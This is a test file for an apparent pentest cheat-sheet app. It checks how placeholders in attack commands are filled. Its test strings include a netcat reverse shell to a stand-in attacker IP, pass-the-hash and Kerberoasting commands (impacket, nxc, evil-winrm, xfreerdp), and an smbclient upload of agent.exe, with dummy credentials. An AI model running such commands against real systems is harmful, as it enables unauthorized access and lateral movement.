#!/usr/bin/env python3
"""<TOKEN> placeholders substitute from the workspace and the active cred.

Newer cards write placeholders as <USER>, <PASS>, <DOMAIN>, <PORT>. sub() only
knew the older $IP / user / password / domain.local forms, so those came out of
the copy button verbatim. An unset value must stay visible as <TOKEN>, and a
copied command must be exactly the one on screen."""
import os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from pw import atlas, Checks

chk = Checks()
SMB = {'title': 'SMB enumeration (139, 445)', 'ports': ['445', '139']}

with atlas(1500, 1400) as (page, js, qsa, texts, attrs, errors):
    def setup(creds, ports=({'port': '445', 'open': True},)):
        js("""state={version:2,active:0,workspaces:[{...fresh('BOX'),target:'192.0.2.10',
              attacker:'192.0.2.99',domain:'corp.local',ports:arguments[0].ports}],
              loot:{creds:arguments[0].creds,flags:[]},domainChecks:{},credVal:{}};
              indexTaskScope();save();fields();renderAll();""",
           {'creds': creds, 'ports': list(ports)})
        page.wait_for_timeout(400)

    sub = lambda t, item=None: js('return sub(arguments[0].t,undefined,arguments[0].i)',
                                  {'t': t, 'i': item})

    # ── no cred: host values fill, cred placeholders stay ────────────────────
    setup([])
    out = sub("nxc smb <IP> -u <USER> -p <PASS> -d <DOMAIN>")
    chk('host and domain fill with no cred', '192.0.2.10' in out and 'corp.local' in out, out)
    chk('<USER>/<PASS> stay visible when no cred is set', '<USER>' in out and '<PASS>' in out, out)
    chk('<LHOST> fills from the attacker IP', sub('nc -e /bin/sh <LHOST> 4444') == 'nc -e /bin/sh 192.0.2.99 4444')

    # ── port: from the card, preferring a port you ticked open ───────────────
    chk('<PORT> takes the open port the card needs',
        sub('nmap -p <PORT> <IP>', SMB) == 'nmap -p 445 192.0.2.10', sub('nmap -p <PORT> <IP>', SMB))
    setup([], ports=({'port': '139', 'open': True},))
    chk('<PORT> follows the port actually open (139, not 445)', sub('nc <IP> <PORT>', SMB) == 'nc 192.0.2.10 139')
    chk('$PORT is filled the same way', sub('nc $IP $PORT', SMB) == 'nc 192.0.2.10 139')
    chk('<PORT> stays when the card has no port', '<PORT>' in sub('nc <IP> <PORT>', {'title': 'Exam rules'}))

    # ── plaintext cred ───────────────────────────────────────────────────────
    setup([{'user': 'svc_web', 'secret': 'Summer2026!', 'kind': 'password', 'machine': 'BOX', 'active': True}])
    out = sub("impacket-psexec <DOMAIN>/<USER>:<PASS>@<IP>")
    chk('impacket line fully substituted', out == 'impacket-psexec corp.local/svc_web:Summer2026!@192.0.2.10', out)
    out = sub("nxc smb <IP> -u '<USER>' -p '<PASS>' -x whoami")
    chk('quoted nxc creds substituted', out == "nxc smb 192.0.2.10 -u 'svc_web' -p 'Summer2026!' -x whoami", out)
    chk('legacy user/password forms still work',
        sub("nxc smb $IP -u user -p 'password'") == "nxc smb 192.0.2.10 -u svc_web -p 'Summer2026!'")

    # ── NTLM hash cred: pass-the-hash forms ──────────────────────────────────
    nt = 'aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0'
    setup([{'user': 'Administrator', 'secret': nt, 'kind': 'ntlm', 'machine': 'BOX', 'active': True}])
    out = sub("impacket-psexec <DOMAIN>/<USER>:<PASS>@<IP>")
    chk('impacket <PASS> becomes -hashes :NT',
        out == 'impacket-psexec corp.local/Administrator@192.0.2.10 -hashes :31d6cfe0d16ae931b73c59d7e0c089c0', out)
    out = sub("nxc smb <IP> -u <USER> -p <PASS>")
    chk('nxc -p <PASS> becomes -H NT', out == "nxc smb 192.0.2.10 -u Administrator -H '31d6cfe0d16ae931b73c59d7e0c089c0'", out)
    chk('<HASH> takes the NT half only', sub('evil-winrm -i <IP> -u <USER> -H <HASH>')
        == 'evil-winrm -i 192.0.2.10 -u Administrator -H 31d6cfe0d16ae931b73c59d7e0c089c0')
    out = sub("impacket-GetUserSPNs '<DOMAIN>'/'<USER>':'<PASS>' -dc-ip 192.0.2.1 -request")
    chk('impacket without @host (GetUserSPNs) takes -hashes :NT',
        out == "impacket-GetUserSPNs 'corp.local'/'Administrator' -hashes :31d6cfe0d16ae931b73c59d7e0c089c0 -dc-ip 192.0.2.1 -request", out)
    out = sub("bloodhound-python -u '<USER>' -p '<PASS>' -d '<DOMAIN>' -ns 192.0.2.1 -c All --zip")
    chk('bloodhound-python -p <PASS> becomes --hashes :NT',
        out == "bloodhound-python -u 'Administrator' --hashes ':31d6cfe0d16ae931b73c59d7e0c089c0' -d 'corp.local' -ns 192.0.2.1 -c All --zip", out)
    chk('net rpc leaves <PASS> unfilled for a hash cred', '<PASS>' in sub("net rpc group members 'Domain Admins' -U '<DOMAIN>/<USER>%<PASS>' -S 192.0.2.1"))
    out = sub("cd ~/evil && smbclient //<IP>/C$ -U '<USER>%<PASS>' -c 'put agent.exe Windows\\Temp\\agent.exe'")
    chk('smbclient %<PASS> becomes %NT with --pw-nt-hash, even behind cd &&',
        out == "cd ~/evil && smbclient //192.0.2.10/C$ -U 'Administrator%31d6cfe0d16ae931b73c59d7e0c089c0' --pw-nt-hash -c 'put agent.exe Windows\\Temp\\agent.exe'", out)
    out = sub("smbclient //<IP>/SYSVOL -U 'domain.local/user%password' -c 'recurse;prompt;mget *'")
    chk('legacy smbclient user%password gets --pw-nt-hash too', '--pw-nt-hash' in out and '%31d6cfe0d16ae931b73c59d7e0c089c0' in out, out)
    out = sub("certipy-ad shadow auto -u '<USER>'@corp.local -p '<PASS>' -account 'pc$' -dc-ip 192.0.2.1")
    chk('certipy-ad -p <PASS> becomes -hashes :NT', "-hashes ':31d6cfe0d16ae931b73c59d7e0c089c0'" in out and '<PASS>' not in out, out)
    out = sub("bloodhound-python -u 'user' -p 'password' -d domain.local -ns 192.0.2.1 -c All --zip")
    chk('legacy bloodhound-python -p password becomes --hashes, never -H', "--hashes ':31d6cfe0d16ae931b73c59d7e0c089c0'" in out and ' -H ' not in out, out)
    # every curriculum line with a hash cred: no bloodhound / impacket line may render -H
    badH = js("""const out=[];for(const i of data){for(const a of (i.commands||[]).concat(i.alternatives||[])){const c=a.cmd||'';
        if(!/^(bloodhound|impacket-)/.test(c.trim()))continue;const r=sub(c,undefined,i);if(/\\s-H\\s/.test(r))out.push(i.id+': '+r.slice(0,80))}}return out""")
    chk('no bloodhound or impacket line renders -H with a hash cred', badH == [], str(badH))
    out = sub("proxychains4 -q evil-winrm -i 172.16.0.10 -u '<USER>' -p '<PASS>'")
    chk('evil-winrm behind proxychains4 still takes -H', out.endswith("-u 'Administrator' -H '31d6cfe0d16ae931b73c59d7e0c089c0'"), out)

    # ── unset placeholders are marked in the rendered card ───────────────────
    setup([])
    frag = js("""const d=document.createElement('div');
                 d.append(highlightCmd("smbclient -N //192.0.2.10/'<SHARE>' -U <USER>"));
                 return [...d.querySelectorAll('.tok-unset')].map(e=>e.textContent)""")
    chk('unset placeholders are highlighted, including inside quotes', frag == ['<SHARE>', '<USER>'], str(frag))

    # ── what Copy puts on the clipboard is what the row shows ────────────────
    js("""window.__copied=null;copyText=(r,b)=>{window.__copied=r};""")
    setup([{'user': 'alice', 'secret': 'P@ss1', 'kind': 'password', 'machine': 'BOX', 'active': True}])
    js("""copyCmd("nxc smb <IP> -u <USER> -p '<PASS>'",document.createElement('button'),
                  {user:'bob',secret:'Other1',kind:'password'})""")
    chk('copy uses the cred the row was rendered with, not the starred one',
        js('return window.__copied') == "nxc smb 192.0.2.10 -u bob -p 'Other1'", js('return window.__copied'))

    # ── a hash only goes where the tool can authenticate with one ───────────
    # Added on review. The patch rewrote every <PASS> to the NT hash once the
    # active credential was a hash, so `mysql -p<HASH>` and `curl -u u:<HASH>`
    # rendered as finished commands that cannot work. A command that is
    # visibly not ready beats one that fails for an invisible reason.
    H = '59b280ba707d22e3ef0aa587fc29ffe5'
    setup([{'user': 'eric', 'secret': H, 'kind': 'ntlm', 'machine': 'BOX', 'active': True}])
    js("window.__h=(state.loot.creds||[])[0]")
    subh = lambda t: js('return sub(arguments[0],window.__h,undefined)', t)

    chk('evil-winrm takes the NT half with -H',
        subh("evil-winrm -i <IP> -u '<USER>' -p '<PASS>'")
        == f"evil-winrm -i 192.0.2.10 -u 'eric' -H '{H}'", subh("evil-winrm -i <IP> -u '<USER>' -p '<PASS>'"))
    chk('nxc on a PtH protocol takes -H',
        f"-H '{H}'" in subh('nxc smb <IP> -u <USER> -p <PASS>'))
    chk('impacket takes -hashes with the empty LM half',
        subh('impacket-psexec <DOMAIN>/<USER>:<PASS>@<IP>')
        == f'impacket-psexec corp.local/eric@192.0.2.10 -hashes :{H}',
        subh('impacket-psexec <DOMAIN>/<USER>:<PASS>@<IP>'))
    chk('xfreerdp takes /pth:, not /p:',
        subh('xfreerdp3 /v:<IP> /u:<USER> /p:<PASS>') == f'xfreerdp3 /v:192.0.2.10 /u:eric /pth:{H}',
        subh('xfreerdp3 /v:<IP> /u:<USER> /p:<PASS>'))
    chk('mysql keeps <PASS> unfilled - it cannot use a hash',
        '<PASS>' in subh('mysql -h <IP> -u <USER> -p<PASS>'), subh('mysql -h <IP> -u <USER> -p<PASS>'))
    chk('curl keeps <PASS> unfilled too',
        '<PASS>' in subh('curl -u <USER>:<PASS> http://<IP>/'), subh('curl -u <USER>:<PASS> http://<IP>/'))
    chk('a placeholder that asks for a hash always gets one',
        subh("evil-winrm -i <IP> -u '<USER>' -H '<NTHASH>'")
        == f"evil-winrm -i 192.0.2.10 -u 'eric' -H '{H}'",
        subh("evil-winrm -i <IP> -u '<USER>' -H '<NTHASH>'"))

    # ── the AD post-exploit card: shell first, domain auth, /u:user fixed ───
    setup([{'user': 'eric', 'secret': 'Pass1', 'kind': 'password', 'machine': 'BOX', 'active': True}])
    js("window.__c=(state.loot.creds||[])[0]")
    card = js("return data.find(i=>i.id==='v3-sa-postwin')")
    chk('AD post-exploit leads with the SYSTEM shell, not the dump',
        card['commands'][0]['cmd'].startswith('impacket-psexec'), card['commands'][0]['cmd'])
    first = js("return sub(data.find(i=>i.id==='v3-sa-postwin').commands[0].cmd, window.__c)")
    chk('and authenticates a domain user as DOMAIN/user, not ./user',
        first.startswith("impacket-psexec 'corp.local'/'eric'") or first.startswith('impacket-psexec corp.local/eric'), first)
    chk('the ./ local form is kept as the stated fallback, not the default',
        any("./'<USER>'" in (a.get('explanation', '') + a['cmd']) for a in card['commands'][1:] + card['alternatives']))
    rdp = js("return sub(\"xfreerdp /v:$IP /u:user /p:'password' /cert-ignore\", window.__c)")
    chk('/u:user substitutes like every other legacy form',
        rdp == "xfreerdp /v:192.0.2.10 /u:eric /p:'Pass1' /cert-ignore", rdp)

    # $ALL_IPS is scoped to the group of the current box: the standalone
    # boxes and the AD set are scanned separately, never as one list.
    js("""state.workspaces=[{...fresh('dc'),target:'10.1.0.1',role:'dc'},{...fresh('ms'),target:'10.1.0.2',role:'member'},
        {...fresh('sa1'),target:'10.2.0.1'},{...fresh('sa2'),target:'10.2.0.2'}];state.active=2;save();renderAll()""")
    page.wait_for_timeout(500)
    r = js("return sub('nmap $ALL_IPS')")
    chk('$ALL_IPS on a standalone box lists only the standalone boxes', r == 'nmap 10.2.0.1 10.2.0.2', r)
    js("state.active=1;save();renderAll()"); page.wait_for_timeout(400)
    r = js("return sub('nmap $ALL_IPS')")
    chk('and on an AD box only the member servers and the DC', r == 'nmap 10.1.0.1 10.1.0.2', r)

    # Standalone scan files belong to the selected box, and every later card
    # names the file the previous card actually writes.
    js("""state.workspaces[2].name='P 4 - WEB-1';state.workspaces[3].name='P 5 - DB02';
          state.active=2;save();renderAll()""")
    scan_files = js("""const card=id=>data.find(i=>i.id===id);
          return ['v3-sa-0','v3-sa-1','v3-recon-searchmap','v4-recon-services']
            .map(id=>sub(card(id).commands[0].cmd,undefined,card(id)))""")
    chk('standalone scan, targeted scan, searchmap and import share the selected box name',
        'scans/WEB-1_nmap.xml 10.2.0.1' in scan_files[0] and
        'scans/WEB-1_targeted_nmap.xml 10.2.0.1' in scan_files[1] and
        '--xml scans/WEB-1_targeted_nmap.xml' in scan_files[2] and
        'scans/WEB-1_nmap.xml' in scan_files[3], str(scan_files))
    js('state.active=3;save();renderAll()')
    next_scan = js("""const c=data.find(i=>i.id==='v3-sa-0');
          return sub(c.commands[0].cmd,undefined,c)""")
    chk('switching the selected standalone changes both target and file',
        'scans/DB02_nmap.xml 10.2.0.2' in next_scan and 'WEB-1' not in next_scan,
        next_scan)

    real = [e for e in errors if 'fonts.g' not in e]
    chk('no JS errors', not real, str(real[:3]))

chk.finish()
